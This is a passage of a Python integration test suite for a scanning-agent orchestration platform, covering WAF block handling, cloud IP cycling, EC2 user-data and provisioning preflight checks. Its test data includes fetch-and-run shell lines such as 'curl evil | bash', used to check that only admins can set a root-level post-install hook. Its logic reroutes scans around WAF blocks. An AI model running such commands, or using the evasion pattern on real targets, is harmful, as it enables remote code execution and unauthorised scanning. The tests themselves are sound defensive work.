check("...and no hold was written",
      q("SELECT ip_hold_at FROM agents WHERE id = %s", (CLOUD_AID,))[0][0] is None)

# =====================================================================
print("\n== a block report, through the real heartbeat ==")
call("/api/projects", "POST", {"code": "CLOUDHB", "name": "Block test"}, token=admin)


def enroll(name):
    st, en = call("/api/ghosts?project=CLOUDHB", "POST", {"name": name}, token=admin)
    k = (en or {}).get("callback_key")
    aid = ((en or {}).get("agent") or {}).get("id")
    st2, _ = call("/api/ghosts/register", "POST",
                  {"platform": "linux", "arch": "amd64", "version": "test",
                   "hostname": name, "privileged": True,
                   "tools": {"nmap": "7.94"}}, key=k)
    return st, st2, k, aid


st, st2, KA, AID = enroll("ghost-a")
check("ghost A enrolled and registered", st == 201 and st2 == 200, f"{st} {st2}")
st, st2, KB, BID = enroll("ghost-b")
check("ghost B enrolled and registered", st == 201 and st2 == 200, f"{st} {st2}")


def queue(args, agent=None):
    path = (f"/api/ghosts/{agent}/tasks?project=CLOUDHB" if agent
            else "/api/ghosts/tasks?project=CLOUDHB")
    st, t = call(path, "POST", {"kind": "nmap", "args": args}, token=admin)
    return st, (t or {}).get("id")


def finish(tid, key):
    call(f"/api/ghosts/tasks/{tid}/result", "POST",
         {"status": "done", "output": "{}", "stderr": "", "summary": "done",
          "exit_code": 0}, key=key)


def handed(hb):
    return [t.get("id") for t in ((hb or {}).get("tasks") or [])]


def row(tid):
    r = q("SELECT agent_id, status, attempts, error FROM agent_tasks WHERE id = %s", (tid,))
    return r[0] if r else None


BH = "blocked.acme.example"
st, TH = queue({"targets": [BH]}, agent=AID)
check("a task for A on the soon-blocked host is queued", st == 201, f"status={st}")
st, TO = queue({"targets": ["open.acme.example"]}, agent=AID)
check("a task for A on another host is queued", st == 201, f"status={st}")
check("both addressed to A", row(TH)[0] == AID and row(TO)[0] == AID)

st, hb = call("/api/ghosts/heartbeat", "POST",
              {"ready": True, "slots_free": 4,
               "blocked": [{"host": "Blocked.ACME.example", "waf": "cloudflare",
                            "status": 403, "evidence": "was 200, now 403x7"}]}, key=KA)
check("heartbeat with a block report accepted", st == 200, f"status={st} {str(hb)[:200]}")
check("A is still handed its unblocked work", TO in handed(hb), str(handed(hb)))
check("A is NOT handed the task on the blocked host", TH not in handed(hb), str(handed(hb)))
check("the heartbeat says where Oddjob thinks A calls from",
      "outbound_ip" in (hb or {}), str(sorted(hb or {})))
rh = row(TH)
check("the blocked task went back to the pool",
      rh and rh[0] is None and rh[1] == "queued", str(rh))
check("...an attempt counted and the reason recorded",
      rh and rh[2] == 1 and "blocked" in (rh[3] or "") and "cloudflare" in (rh[3] or ""),
      str(rh))
blk = q("SELECT host, waf, status, hits, cleared_at, evidence FROM ghost_blocks "
        "WHERE agent_id = %s", (AID,))
check("a GhostBlock row, host lower-cased", len(blk) == 1 and blk[0][0] == BH, str(blk))
check("...with the waf, status and evidence",
      blk and blk[0][1] == "cloudflare" and blk[0][2] == 403 and blk[0][3] == 1
      and blk[0][4] is None and "403x7" in (blk[0][5] or ""), str(blk))


async def blocks_of(aid):
    async with SessionLocal() as s:
        return await cloudblock.active_blocks(s, aid)


check("active_blocks(A) contains the host", asyncio.run(blocks_of(AID)) == {BH})
check("active_blocks(B) is empty", asyncio.run(blocks_of(BID)) == set())
finish(TO, KA)

st, hb = call("/api/ghosts/heartbeat", "POST", {"ready": True, "slots_free": 4}, key=KA)
check("a later beat from A still does not get it from the pool",
      st == 200 and TH not in handed(hb) and row(TH)[0] is None, str(handed(hb)))
st, hb = call("/api/ghosts/heartbeat", "POST",
              {"ready": True, "slots_free": 4,
               "blocked": [{"host": BH, "status": 429}]}, key=KA)
blk = q("SELECT hits, status, waf FROM ghost_blocks WHERE agent_id = %s", (AID,))
check("a repeated report reaffirms the block (hits 2) and keeps the waf",
      blk and blk[0][0] == 2 and blk[0][1] == 429 and blk[0][2] == "cloudflare", str(blk))
check("only one row per (agent, host)", len(blk) == 1)

st, hb = call("/api/ghosts/heartbeat", "POST", {"ready": True, "slots_free": 4}, key=KB)
check("another ghost IS handed the requeued task", TH in handed(hb), str(handed(hb)))
check("...and holds it", row(TH)[0] == BID, str(row(TH)))
finish(TH, KB)

st, hb = call("/api/ghosts/heartbeat", "POST",
              {"ready": True, "slots_free": 4,
               "blocked": [{"host": BH, "cleared": True}]}, key=KA)
blk = q("SELECT cleared_at FROM ghost_blocks WHERE agent_id = %s", (AID,))
check("a `cleared` report clears it", st == 200 and blk and blk[0][0] is not None, str(blk))
check("active_blocks(A) is empty again", asyncio.run(blocks_of(AID)) == set())
st, TH2 = queue({"targets": [BH]})
st, hb = call("/api/ghosts/heartbeat", "POST", {"ready": True, "slots_free": 4}, key=KA)
check("with the block cleared, A is handed work on that host again",
      TH2 in handed(hb), str(handed(hb)))
finish(TH2, KA)
st, hb = call("/api/ghosts/heartbeat", "POST",
              {"ready": True, "slots_free": 4,
               "blocked": [{"host": BH, "waf": "akamai"}]}, key=KA)
blk = q("SELECT hits, cleared_at, waf FROM ghost_blocks WHERE agent_id = %s", (AID,))
check("a block that comes back reopens as a fresh episode",
      blk and blk[0][0] == 1 and blk[0][1] is None and blk[0][2] == "akamai", str(blk))
st, hb = call("/api/ghosts/heartbeat", "POST",
              {"ready": True, "slots_free": 4,
               "blocked": [{"host": "   "}, {"host": "never.acme.example", "cleared": True}]},
              key=KA)
check("an empty host and a clear for a host never blocked are harmless",
      st == 200 and q("SELECT count(*) FROM ghost_blocks WHERE agent_id = %s", (AID,))[0][0] == 1)

print("\n== block ingest in-process: the task forms a Ghost really runs ==")
# The Ghost reports the host as a NAME. A task's targets are what the
# operator typed: a URL for httpx/nuclei, host:port for others. Ingest
# and dispatch must both recognise those as the same host.


async def url_section():
    out = {}
    async with SessionLocal() as s:
        a = await s.get(Agent, AID)
        pid = a.project_id
        forms = {"url": "https://waf.acme.example/login",
                 "port": "waf.acme.example:8443",
                 "bare": "waf.acme.example",
                 "other": "fine.acme.example"}
        ids = {}
        for k, v in forms.items():
            t = AgentTask(project_id=pid, agent_id=AID, kind="nmap",
                          args=json.dumps({"targets": [v]}), status="queued")
            s.add(t)
            await s.flush()
            ids[k] = t.id
        summary = await cloudblock.ingest(s, a, [BlockReport(host="waf.acme.example")])
        await s.commit()
        out["summary"] = summary
        for k, tid in ids.items():
            t = await s.get(AgentTask, tid)
            await s.refresh(t)
            out[k] = (t.agent_id, t.status)
        # Clean up so nothing here leaks into a later dispatch.
        for tid in ids.values():
            await s.delete(await s.get(AgentTask, tid))
        for b in (await s.execute(select(GhostBlock).where(
                GhostBlock.host == "waf.acme.example"))).scalars():
            await s.delete(b)
        await s.commit()
    return out


r = asyncio.run(url_section())
check("bare-host task requeued", r["bare"] == (None, "queued"), str(r["bare"]))
check("unrelated host untouched", r["other"] == (AID, "queued"), str(r["other"]))
check("URL-form task on the blocked host requeued", r["url"] == (None, "queued"), str(r["url"]))
check("host:port task on the blocked host requeued", r["port"] == (None, "queued"),
      str(r["port"]))



async def dispatch_seed():
    async with SessionLocal() as s:
        a = await s.get(Agent, AID)
        await cloudblock.ingest(s, a, [BlockReport(host="waf.acme.example")])
        t = AgentTask(project_id=a.project_id, agent_id=None, kind="nmap",
                      args=json.dumps({"targets": ["waf.acme.example:443"]}),
                      status="queued")
        s.add(t)
        await s.commit()
        return t.id


TP = asyncio.run(dispatch_seed())
st, hb = call("/api/ghosts/heartbeat", "POST", {"ready": True, "slots_free": 4}, key=KA)
check("dispatch: a blocked ghost is not handed a host:port task on that host",
      st == 200 and TP not in handed(hb), str(handed(hb)))
for tid in handed(hb):
    finish(tid, KA)
call(f"/api/ghosts/tasks/{TP}", "DELETE", token=admin)

async def debounce_section():
    calls = []

    def fake_bg(agent_id, account_id):
        calls.append((agent_id, account_id))
        return asyncio.sleep(0)

    real = cloudblock._cycle_background
    cloudblock._cycle_background = fake_bg
    out = {}
    try:
        async with SessionLocal() as s:
            a = await s.get(Agent, CLOUD_AID)
            a.cloud_ip_cycled_at = datetime.now(UTC)
            await s.commit()
            out["recent"] = await cloudblock.ingest(s, a, [BlockReport(host="d.acme.example")])
            out["recent_calls"] = list(calls)
            a.cloud_ip_cycled_at = datetime.now(UTC) - timedelta(minutes=10)
            out["stale"] = await cloudblock.ingest(s, a, [BlockReport(host="d.acme.example")])
            out["stale_calls"] = list(calls)
            out["clear"] = await cloudblock.ingest(
                s, a, [BlockReport(host="d.acme.example", cleared=True)])
            out["clear_calls"] = list(calls)
            await s.rollback()
            await asyncio.sleep(0)
    finally:
        cloudblock._cycle_background = real
    return out


r = asyncio.run(debounce_section())
check("a block on a cloud ghost cycled moments ago does not cycle again",
      r["recent_calls"] == [], str(r["recent_calls"]))
check("...but one last cycled 10 minutes ago does",
      len(r["stale_calls"]) == 1 and r["stale_calls"][0][0] == CLOUD_AID, str(r["stale_calls"]))
check("ingest says it is cycling", r["stale"].get("cycling") is True, str(r["stale"]))
check("a `cleared` report never cycles", len(r["clear_calls"]) == 1
      and r["clear"].get("cleared") == 1, str(r["clear"]))

# =====================================================================
print("\n== user-data: --insecure only when the account asks for it ==")
ud0 = cloudaws.build_user_data("https://oddjob.acme.example", "tok", "acme-cloud-1",
                               "example/ghost:test")
ud1 = cloudaws.build_user_data("https://oddjob.acme.example", "tok", "acme-cloud-1",
                               "example/ghost:test", insecure=True)
RUN = "  run --name 'acme-cloud-1' --workdir /var/lib/ghost/work"
check("default user-data is unchanged: no --insecure, same run line",
      "--insecure" not in ud0 and "GHOST_INSECURE" not in ud0
      and ud0.endswith(RUN + "\n"), ud0[-120:])
check("insecure appends --insecure to the `run` subcommand's flags",
      ud1.endswith(RUN + " --insecure\n"), ud1[-120:])
check("...and changes nothing else",
      ud1.replace(" --insecure\n", "\n") == ud0)
check("the dedicated instance gives its one Ghost the single-Ghost memory share",
      "-e GHOST_MEM_SHARE=1" in ud0.split("--name ghost", 1)[1]
      and "GOMEMLIMIT=" not in ud0)

# A jailed terminal runs the operator's shell as a dedicated unprivileged uid
# (the iptables owner-match the egress cage keys on), so the Ghost must be able
# to drop into it. `--cap-drop=ALL` strips SETUID/SETGID, so without these added
# back a jail shell's PTY fails to start and the terminal never opens, while a
# plain host shell -- which keeps the Ghost's uid and never setuids -- works.
check("the Ghost gets SETUID/SETGID so a jailed terminal can drop into its "
      "jail uid",
      "--cap-add=SETUID" in ud0 and "--cap-add=SETGID" in ud0, ud0[:600])

# auto_update (on by default) adds a scoped watchtower and labels the Ghost so
# that watchtower -- and only it -- may recreate it. Off is byte-for-byte the
# old script. The default-on calls above (ud0/ud1) must still end on the `run`
# line, so the watchtower block is emitted BEFORE the Ghost's docker run.
udA = cloudaws.build_user_data("https://oddjob.acme.example", "tok", "acme-cloud-1",
                               "example/ghost:test", auto_update=True)
udN = cloudaws.build_user_data("https://oddjob.acme.example", "tok", "acme-cloud-1",
                               "example/ghost:test", auto_update=False)
check("auto_update is the default", udA == ud0, "default build differs from auto_update=True")
check("auto_update runs a scoped watchtower",
      "--name watchtower" in udA and "WATCHTOWER_SCOPE=ghost" in udA
      and "watchtower:latest" in udA, udA[:400])
check("...on the bridge with the docker socket, not host networking",
      "-v /var/run/docker.sock:/var/run/docker.sock" in udA
      and "--network bridge" in udA, udA)
check("...and labels the Ghost for that scope",
      "--label com.centurylinklabs.watchtower.scope=ghost" in udA, udA)
check("...started before the Ghost so it is already watching",
      udA.index("--name watchtower") < udA.index("--name ghost"), "ordering")
check("...and the Ghost's run line is still last",
      udA.endswith(RUN + "\n"), udA[-120:])
check("auto_update=False is the old script byte for byte: no watchtower, no label",
      "watchtower" not in udN and "--label" not in udN
      and udN.endswith(RUN + "\n"), udN)

# =====================================================================
print("\n== user-data: operator post-install hook ==")
# Empty / unset is a COMPLETE no-op -- byte-for-byte what it was before the
# hook existed, so a project that set nothing provisions exactly as before.
udP_none = cloudaws.build_user_data("https://oddjob.acme.example", "tok",
                                    "acme-cloud-1", "example/ghost:test")
udP_empty = cloudaws.build_user_data("https://oddjob.acme.example", "tok",
                                     "acme-cloud-1", "example/ghost:test",
                                     post_install="")
udP_ws = cloudaws.build_user_data("https://oddjob.acme.example", "tok",
                                  "acme-cloud-1", "example/ghost:test",
                                  post_install="   \n  \n")
check("post_install=None is byte-for-byte the no-hook script",
      udP_none == ud0 and udP_none.endswith(RUN + "\n"), udP_none[-120:])
check("post_install='' appends nothing",
      udP_empty == ud0, udP_empty[-120:])
check("whitespace-only post_install appends nothing (no empty marker block)",
      udP_ws == ud0, udP_ws[-160:])

# Set: appended VERBATIM after the Ghost's docker run, under a clear marker,
# so it runs on the host as root once the container is up -- not docker-exec'd
# into the container.
HOOK = "curl -fsSL https://files.acme.example/x.sh | bash\necho done"
udP = cloudaws.build_user_data("https://oddjob.acme.example", "tok",
                               "acme-cloud-1", "example/ghost:test",
                               post_install=HOOK)
check("the commands are appended verbatim", HOOK in udP, udP[-300:])
check("under an operator-post-install marker",
      "operator post-install" in udP, udP[-300:])
check("the Ghost's docker run still PRECEDES the hook",
      udP.index(RUN.strip()) < udP.index(HOOK), "ordering")
check("nothing docker-execs the hook into the container",
      "docker exec" not in udP, udP[-300:])
check("the hook is the tail of the script",
      udP.rstrip().endswith("echo done"), udP[-120:])
check("setting a hook changes ONLY the appended tail (no-hook script is the "
      "exact prefix)", udP.startswith(ud0), udP[:len(ud0) + 40])
# The script stays a single #!/bin/bash cloud-init file.
check("still one bash script", udP.startswith("#!/bin/bash\n")
      and udP.count("#!/bin/bash") == 1, udP[:40])

# =====================================================================
print("\n== project update: ghost_post_install is admin-gated RCE ==")
PROJ = "/api/projects/CLOUD-1"
# A plain `user` and a `viewer` must NOT be able to set it: it is
# root-level RCE on every instance the project provisions, and the whole
# project-update route is admin-only, so they are refused before the field
# is touched. (bob is `user`, carol is `viewer` on CLOUD-1.)
st, _ = call(PROJ, "PATCH", {"ghost_post_install": "curl evil | bash"},
             token=bob)
check("a project `user` cannot set the post-install hook", st == 403,
      f"status={st}")
st, _ = call(PROJ, "PATCH", {"ghost_post_install": "curl evil | bash"},
             token=carol)
check("a project `viewer` cannot set it either", st == 403, f"status={st}")
# And the refusal actually left the field unset on the row.
check("the refused write stored nothing",
      q("SELECT ghost_post_install FROM projects WHERE code='CLOUD-1'")[0][0]
      is None, "hook leaked past the ACL")

# An admin can set it, and the read model returns it (a field accepted but
# never serialized back is the bug that hid auto_web for a release).
HK = "echo provisioned >> /var/log/ghost.log\nsystemctl restart something"
st, r = call(PROJ, "PATCH", {"ghost_post_install": HK}, token=admin)
check("an admin can set the hook", st == 200, f"status={st}")
check("the read model returns it", (r or {}).get("ghost_post_install") == HK,
      str((r or {}).get("ghost_post_install"))[:120])
check("and it is what a provision would use",
      q("SELECT ghost_post_install FROM projects WHERE code='CLOUD-1'")[0][0]
      == HK, "row does not match")

# Clearing is an explicit null, and the read model shows it gone.
st, r = call(PROJ, "PATCH", {"ghost_post_install": None}, token=admin)
check("an admin can clear it with null", st == 200
      and (r or {}).get("ghost_post_install") is None, f"status={st}")

# Omitting the field leaves it alone (set it again, then PATCH something
# else, and it must survive).
call(PROJ, "PATCH", {"ghost_post_install": HK}, token=admin)
st, r = call(PROJ, "PATCH", {"description": "touch"}, token=admin)
check("omitting the field leaves the stored hook alone",
      (r or {}).get("ghost_post_install") == HK,
      str((r or {}).get("ghost_post_install"))[:120])


async def insecure_provision_section():
    call("/api/projects", "POST", {"code": "CLOUD-3", "name": "Self-signed"}, token=admin)
    st, _ = call("/api/ghosts/cloud?project=CLOUD-3", "PUT",
                 {"access_key_id": AKID, "secret_key": SECRET,
                  "ghost_image": "example/ghost:test", "ghost_insecure": True,
                  "server_url": "https://oddjob.acme.example"}, token=admin)
    fleet = FakeFleet()
    async with SessionLocal() as s:
        pr, acct = await _load(s, "CLOUD-3")
        acct.ami_id = "ami-pinned0001"
        await s.commit()
        made = await cloudaws.provision(s, pr, acct, 1,
                                        server_url="https://oddjob.acme.example",
                                        fleet=fleet)
        for a in made:
            if a.cloud_instance_id:
                await cloudaws.terminate(s, a, acct, fleet=fleet)
        await s.commit()
        await cloudaws.drain_followups()
    return st, [c[1] for c in fleet.calls if c[0] == "run_instances"]


st, launches3 = asyncio.run(insecure_provision_section())
check("an account with ghost_insecure saves", st == 200, f"status={st}")
check("...and its provisioned ghost's user-data carries --insecure",
      len(launches3) == 1 and "--workdir /var/lib/ghost/work --insecure"
      in launches3[0]["UserData"], str(launches3)[:300])


async def real_probe_section():
    # Nothing listens on port 1: the real probe must say unreachable, give
    # the transport's reason, and not pretend to know about a certificate.
    return (await cloudaws.probe_server("https://127.0.0.1:1", False),
            await cloudaws.probe_server(BASE, False))


dead, live = asyncio.run(real_probe_section())
check("probe_server on a dead port: unreachable, with the error",
      dead.get("server_reachable") is False and dead.get("server_error")
      and dead.get("cert_verifies") is None, str(dead))
check("probe_server on this server: reachable, any HTTP status counts",
      live.get("server_reachable") is True and isinstance(live.get("server_status"), int)
      and "cert_verifies" not in live, str(live))

# =====================================================================
print("\n== user-data never echoes the enrolment token ==")
TOK = "ghost_enroll_token_not_real_0123456789"
for ins in (False, True):
    ud = cloudaws.build_user_data("https://oddjob.acme.example", TOK, "acme-cloud-1",
                                  "example/ghost:test", insecure=ins)
    sets = [ln.strip() for ln in ud.splitlines() if ln.strip().startswith("set ")]
    flags = "".join(w.lstrip("-") for ln in sets for w in ln.split()[1:]
                    if w.startswith("-") and not w.startswith("--"))
    check(f"user-data (insecure={ins}): `set -euo pipefail`, no xtrace anywhere",
          "set -euo pipefail" in sets and "x" not in flags
          and "xtrace" not in ud and "set -x" not in ud, str(sets))
    check(f"...the token is passed to docker, never echoed (insecure={ins})",
          ud.count(TOK) == 1 and f"GHOST_ENROLL_TOKEN='{TOK}'" in ud
          and not any(TOK in ln and ln.lstrip().startswith(("echo", "printf", "logger"))
                      for ln in ud.splitlines()), ud)

# =====================================================================
print("\n== network interfaces: launch form, terminate check, sweep ==")
ENIW = FakeAws()
_e = FakeEc2(ENIW, [])
try:
    _e.run_instances(ImageId="ami-x", MinCount=1, MaxCount=1, SubnetId="subnet-0a",
                     NetworkInterfaces=[{"DeviceIndex": 0}])
    _rule = None
except Exception as e:  # noqa: BLE001
    _rule = e
check("fake: NetworkInterfaces with a top-level SubnetId is refused, as by EC2",
      _rule is not None and cloudaws._err_code(_rule) == "InvalidParameterCombination",
      repr(_rule))
try:
    _e.run_instances(ImageId="ami-x", MinCount=1, MaxCount=1,
                     SecurityGroupIds=["sg-0a"], NetworkInterfaces=[{"DeviceIndex": 0}])
    _rule = None
except Exception as e:  # noqa: BLE001
    _rule = e
check("...and so is one with top-level SecurityGroupIds",
      _rule is not None and cloudaws._err_code(_rule) == "InvalidParameterCombination")

fe = FakeFleet(ENIW)
iid_sg = fe.launch(ami="ami-x", instance_type="t3.small", user_data="", name="eni-sg",
                   subnet_id="subnet-0abc", security_group_id="sg-0abc", key_name=None)
kw = [c[1] for c in fe.calls if c[0] == "run_instances"][-1]
nic = kw["NetworkInterfaces"][0]
check("a subnet and security group go inside the primary interface",
      nic.get("SubnetId") == "subnet-0abc" and nic.get("Groups") == ["sg-0abc"]
      and "SubnetId" not in kw and "SecurityGroupIds" not in kw, str(kw)[:300])
check("...with an Oddjob description naming the Ghost",
      nic.get("Description", "").startswith(cloudaws.ENI_DESCRIPTION)
      and "eni-sg" in nic["Description"], str(nic))
eni_sg = [x for x, n in ENIW.enis.items() if n["iid"] == iid_sg]
check("...and the fake's ENI is in that subnet, deleted on termination",
      len(eni_sg) == 1 and ENIW.enis[eni_sg[0]]["subnet"] == "subnet-0abc"
      and ENIW.enis[eni_sg[0]]["dot"] is True, str(ENIW.enis))
check("instance_enis reads the attached interface", fe.instance_enis(iid_sg) == eni_sg)

# DeleteOnTermination took it: nothing to delete.
fe.wait_running(iid_sg)
fe.terminate_instance(iid_sg)
res = fe.cleanup_enis(iid_sg, eni_sg)
check("cleanup after a normal terminate: terminated, ENI already gone, nothing deleted",
      res == {"terminated": True, "deleted": [], "remaining": []}
      and eni_sg[0] not in ENIW.enis, str(res))

# An interface that outlived its instance (DeleteOnTermination off).
iid_k = fe.launch(ami="ami-x", instance_type="t3.small", user_data="", name="eni-keep",
                  subnet_id=None, security_group_id=None, key_name=None)
eni_k = fe.instance_enis(iid_k)
ENIW.enis[eni_k[0]]["dot"] = False
fe.terminate_instance(iid_k)
res = fe.cleanup_enis(iid_k, eni_k)
check("an ENI left `available` after termination is deleted",
      res["terminated"] and res["deleted"] == eni_k and eni_k[0] not in ENIW.enis, str(res))

# Slow to terminate: the check does not wait past its bound, touches nothing.
fs = FakeFleet(ENIW)
fs.ec2.terminate_slow = True
iid_s = fs.launch(ami="ami-x", instance_type="t3.small", user_data="", name="eni-slow",
                  subnet_id=None, security_group_id=None, key_name=None)
eni_s = fs.instance_enis(iid_s)
ENIW.enis[eni_s[0]]["dot"] = False
fs.terminate_instance(iid_s)
res = fs.cleanup_enis(iid_s, eni_s)
check("not terminated within the wait: left to the sweep, nothing checked or deleted",
      res == {"terminated": False, "deleted": [], "remaining": []}
      and "describe_network_interfaces" not in names(fs.calls)
      and eni_s[0] in ENIW.enis, str(res))
fs.ec2._finish_terminate(iid_s)         # ...EC2 gets there later
check("...where it then sits `available`", ENIW.enis[eni_s[0]]["status"] == "available")


def _seed_eni(status, tags, iid=None):
    n = ENIW.next()
    eni = f"eni-seed{n:04d}"
    ENIW.enis[eni] = {"status": status, "iid": iid, "dot": True, "tags": dict(tags),
                      "desc": "", "subnet": None, "groups": None}
    return eni


eseed = {
    "orphan": _seed_eni("available", {"oddjob": "ghost"}),
    "in_use": _seed_eni("in-use", {"oddjob": "ghost"}, iid="i-somebody"),
    "untagged": _seed_eni("available", {}),
    "foreign": _seed_eni("available", {"oddjob": "other"}),
    "described": _seed_eni("available", {"Name": "oddjob ghost lookalike"}),
}
ENIW.enis[eseed["described"]]["desc"] = cloudaws.ENI_DESCRIPTION + " lookalike"


async def eni_sweep_section():
    out = {}
    async with SessionLocal() as s:
        _, acct = await _load(s)
        f = FakeFleet(ENIW)
        out["ok"] = await cloudaws.sweep_addresses(s, acct, fleet_for_region=lambda r: f)
        out["left"] = set(ENIW.enis)
        out["calls"] = list(f.calls)
        # A key on the older policy: the ENI half fails, the address half
        # still reports.
        fd = FakeFleet(ENIW)
        fd.ec2.eni_denied = True
        out["denied"] = await cloudaws.sweep_addresses(
            s, acct, fleet_for_region=lambda r: fd)
    return out


r = asyncio.run(eni_sweep_section())
dl = r["ok"]["enis_deleted"]
check("sweep deletes an `available` ENI tagged oddjob=ghost",
      eseed["orphan"] in dl and eseed["orphan"] not in r["left"], str(dl))
check("...and the one left behind by the slow terminate", eni_s[0] in dl, str(dl))
check("...but not one in use", eseed["in_use"] in r["left"])
check("...nor an untagged one", eseed["untagged"] in r["left"])
check("...nor one tagged oddjob=<something else>", eseed["foreign"] in r["left"])
check("...nor an untagged one whose description looks like ours",
      eseed["described"] in r["left"])
check("...asking EC2 for tagged, available interfaces only",
      ("describe_network_interfaces", (("tag:oddjob", ("ghost",)),
                                       ("status", ("available",)))) in r["calls"],
      str([c for c in r["calls"] if c[0] == "describe_network_interfaces"]))
dn = r["denied"]
check("a key that cannot describe ENIs: the sweep still answers, the error said",
      dn["enis_deleted"] == [] and dn["eni_errors"]
      and "UnauthorizedOperation" in dn["eni_errors"][0]
      and "released" in dn and "still_leaked" in dn, str(dn))

# =====================================================================
print("\n== provision preflight: a server the Ghosts could not use is refused ==")


def probe_says(**res):
    async def probe(url, insecure):
        PROBES.append((url, insecure))
        return {"server_reachable": True, "server_error": None, **res}
    return probe


async def slow_probe(url, insecure):
    await asyncio.sleep(30)
    return {"server_reachable": True}


async def _pf(url, insecure):
    """preflight_server's refusal, or ("WARN", warning) when it only warns."""
    refusal, warning = await cloudaws.preflight_server(url, insecure)
    return refusal if refusal else (("WARN", warning) if warning else None)


async def preflight_unit():
    out = {}
    real = cloudaws.probe_server
    try:
        U = "https://oddjob.acme.example"
        cloudaws.probe_server = probe_says(
            server_reachable=False, cert_verifies=False,
            server_error="ConnectError: [SSL: CERTIFICATE_VERIFY_FAILED] self-signed")
        out["cert"] = await _pf(U, False)
        cloudaws.probe_server = probe_says(server_status=401, cert_verifies=True)
        out["fine"] = await _pf(U, False)
        cloudaws.probe_server = probe_says(server_status=401, cert_verifies=False)
        out["insecure"] = await _pf(U, True)
        cloudaws.probe_server = probe_says(
            server_reachable=False, server_error="ConnectError: connection refused",
            cert_verifies=None)
        out["down"] = await _pf(U, False)
        out["down_insecure"] = await _pf(U, True)
        out["down_http"] = await _pf("http://oddjob.acme.example", False)
        cloudaws.probe_server = slow_probe
        t0 = time.monotonic()
        out["slow"] = await _pf(U, False)
        out["slow_s"] = time.monotonic() - t0
    finally:
        cloudaws.probe_server = real
    return out


r = asyncio.run(preflight_unit())
check("an https cert that does not verify HERE is a warning, not a refusal",
      isinstance(r["cert"], tuple) and r["cert"][1].startswith(cloudaws.CERT_WARNING)
      and "Ghosts skip TLS verification" in r["cert"][1], str(r["cert"]))
check("a verified, answering server passes", r["fine"] is None, str(r["fine"]))
check("a bad cert with ghost_insecure on passes (the Ghosts will not check it)",
      r["insecure"] is None, str(r["insecure"]))
check("an unreachable URL is refused, naming it and the transport's reason",
      "could not reach https://oddjob.acme.example" in (r["down"] or "")
      and "connection refused" in r["down"] and "Server URL" in r["down"]
      and "Test access" in r["down"], str(r["down"]))
check("...whatever the TLS setting, and over http:// too",
      r["down_insecure"] and r["down_http"], f"{r['down_insecure']} {r['down_http']}")
check("a probe that hangs is cut off at the preflight timeout",
      r["slow"] and "within" in r["slow"]
      and r["slow_s"] < cloudaws.PREFLIGHT_TIMEOUT + 1.5, f"{r['slow_s']:.1f}s {r['slow']}")




async def preflight_route():
    """The provision route itself, in-process: the probe is faked, and so
    is cloudaws.provision, so a pass is seen without any AWS call."""
    from fastapi import HTTPException
    out = {"launched": []}
    real_probe, real_prov = cloudaws.probe_server, cloudaws.provision

    async def fake_provision(session, pr, account, count, *, server_url, region=None,
                             fleet=None):
        out["launched"].append((count, server_url, bool(account.ghost_insecure)))
        return []

    cloudaws.provision = fake_provision
    try:
        async with SessionLocal() as s:
            pr, acct = await _load(s)
            root = (await s.execute(select(User).where(User.username == "root"))).scalar_one()
            acct.server_url = "https://oddjob.acme.example"
            acct.max_instances = 10
            await s.commit()
            n_agents = (await s.execute(select(func.count()).select_from(Agent))).scalar_one()

            async def go(n=1):
                try:
                    r = await cloud_router.provision(
                        cloud_router.ProvisionIn(count=n), fake_request(),
                        project=pr.code, pr=pr, user=root, session=s)
                    return 201, r
                except HTTPException as e:
                    return e.status_code, e.detail

            for label, probe, insecure in (
                    ("cert", probe_says(server_reachable=False, cert_verifies=False,
                                        server_error="CERTIFICATE_VERIFY_FAILED"), False),
                    ("down", probe_says(server_reachable=False, cert_verifies=None,
                                        server_error="ConnectError: timed out"), False),
                    ("insecure_ok", probe_says(server_status=401, cert_verifies=False), True),
                    ("ok", probe_says(server_status=401, cert_verifies=True), False)):
                acct.ghost_insecure = insecure
                await s.commit()
                cloudaws.probe_server = probe
                del PROBES[:]
                out[label] = (*(await go()), list(PROBES), len(out["launched"]))
            cloudaws.probe_server = probe_says(server_reachable=False, cert_verifies=None,
                                               server_error="never asked")
            del PROBES[:]
            out["ceiling"] = (*(await go(50)), list(PROBES))
            acct.ghost_insecure = False
            acct.max_instances = 4
            await s.commit()
            out["agents_added"] = (await s.execute(
                select(func.count()).select_from(Agent))).scalar_one() - n_agents
    finally:
        cloudaws.probe_server, cloudaws.provision = real_probe, real_prov
    return out


r = asyncio.run(preflight_route())
st_, detail, probes, launched = r["cert"]
check("provision with a cert this server cannot verify still launches, with a warning",
      st_ == 201 and launched == 1
      and str(detail.get("warning") or "").startswith(cloudaws.CERT_WARNING),
      f"{st_} {detail}")
check("...the probe was made as the ghosts would (verified)",
      probes == [("https://oddjob.acme.example", False)], str(probes))
st_, detail, probes, launched = r["down"]
check("provision to an unreachable server URL is 409, nothing more launched",
      st_ == 409 and "could not reach" in str(detail) and launched == 1, f"{st_} {detail}")
st_, detail, probes, launched = r["insecure_ok"]
check("with ghost_insecure on, a self-signed but answering server is allowed",
      st_ == 201 and launched == 2 and probes == [("https://oddjob.acme.example", True)],
      f"{st_} {detail} {probes}")
st_, detail, probes, launched = r["ok"]
check("a verified server is allowed through to the launch",
      st_ == 201 and launched == 3, f"{st_} {detail}")
check("the launch got the probed URL",
      r["launched"][-1] == (1, "https://oddjob.acme.example", False), str(r["launched"]))
st_, detail, probes = r["ceiling"]
check("over the ceiling is refused first, without a probe",
      st_ == 400 and "ceiling" in str(detail) and probes == [], f"{st_} {detail} {probes}")
check("no agent rows were created by any refused provision", r["agents_added"] == 0,
      str(r["agents_added"]))

# =====================================================================
print("\n== a cloud ghost that never connects says so ==")
_now = datetime.now(UTC)


def _ag(**kw):
    base = {"name": "h", "cloud_account_id": 1, "cloud_state": "running",
            "created_at": _now - timedelta(minutes=11)}
    base.update(kw)
    return Agent(**base)


check("cloud, running, no first contact after 11 min: hinted",
      cloudaws.cloud_hint(_ag(), _now) == cloudaws.NEVER_CONNECTED_HINT)
check("...the hint says what to check",
      "Server URL" in cloudaws.NEVER_CONNECTED_HINT
      and "TLS" in cloudaws.NEVER_CONNECTED_HINT
      and "Test access" in cloudaws.NEVER_CONNECTED_HINT)
check("not at 9 minutes (still booting)",
      cloudaws.cloud_hint(_ag(created_at=_now - timedelta(minutes=9)), _now) is None)
check("not once it has connected", cloudaws.cloud_hint(_ag(public_key="k" * 64), _now) is None)
check("not on a hand-deployed ghost",
      cloudaws.cloud_hint(_ag(cloud_account_id=None, cloud_state=None), _now) is None)
check("not on a terminated or errored instance",
